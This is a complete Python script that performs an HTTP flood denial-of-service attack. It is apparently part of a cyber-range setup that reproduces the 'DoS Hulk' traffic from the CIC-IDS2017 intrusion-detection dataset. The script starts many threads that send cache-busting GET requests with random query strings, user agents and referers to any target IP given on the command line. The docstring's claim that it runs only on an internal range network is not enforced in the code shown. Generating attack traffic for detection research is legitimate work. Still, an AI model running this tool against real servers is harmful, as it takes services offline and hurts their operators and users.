"""HTTP flood (like the 'DoS Hulk' attack in CIC-IDS2017): many threads send GET requests with random
query strings and headers so caching cannot help the server.

    python3 httpflood.py <target-ip> [seconds] [threads]

Runs only inside the --internal range network (the controller refuses any other target).
"""
import random
import string
import sys
import threading
import time
import urllib.request

host = sys.argv[1]
seconds = float(sys.argv[2]) if len(sys.argv) > 2 else 30
n = int(sys.argv[3]) if len(sys.argv) > 3 else 30
end = time.time() + seconds
sent = [0]
AGENTS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "Mozilla/5.0 (X11; Linux x86_64)",
          "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_5)", "curl/8.4.0"]


def worker():
    while time.time() < end:
        q = "".join(random.choices(string.ascii_letters, k=random.randint(4, 12)))
        req = urllib.request.Request(f"http://{host}/?{q}={random.randint(0, 99999)}",
                                     headers={"User-Agent": random.choice(AGENTS), "Cache-Control": "no-cache",
                                              "Referer": f"http://{host}/{q}"})
        try:
            urllib.request.urlopen(req, timeout=2).read()
        except Exception:
            pass
        sent[0] += 1


ts = [threading.Thread(target=worker, daemon=True) for _ in range(n)]
for t in ts:
    t.start()
while time.time() < end:
    time.sleep(5)
    print(f"http flood: {sent[0]} requests sent", flush=True)
print(f"http flood: done, {sent[0]} requests", flush=True)
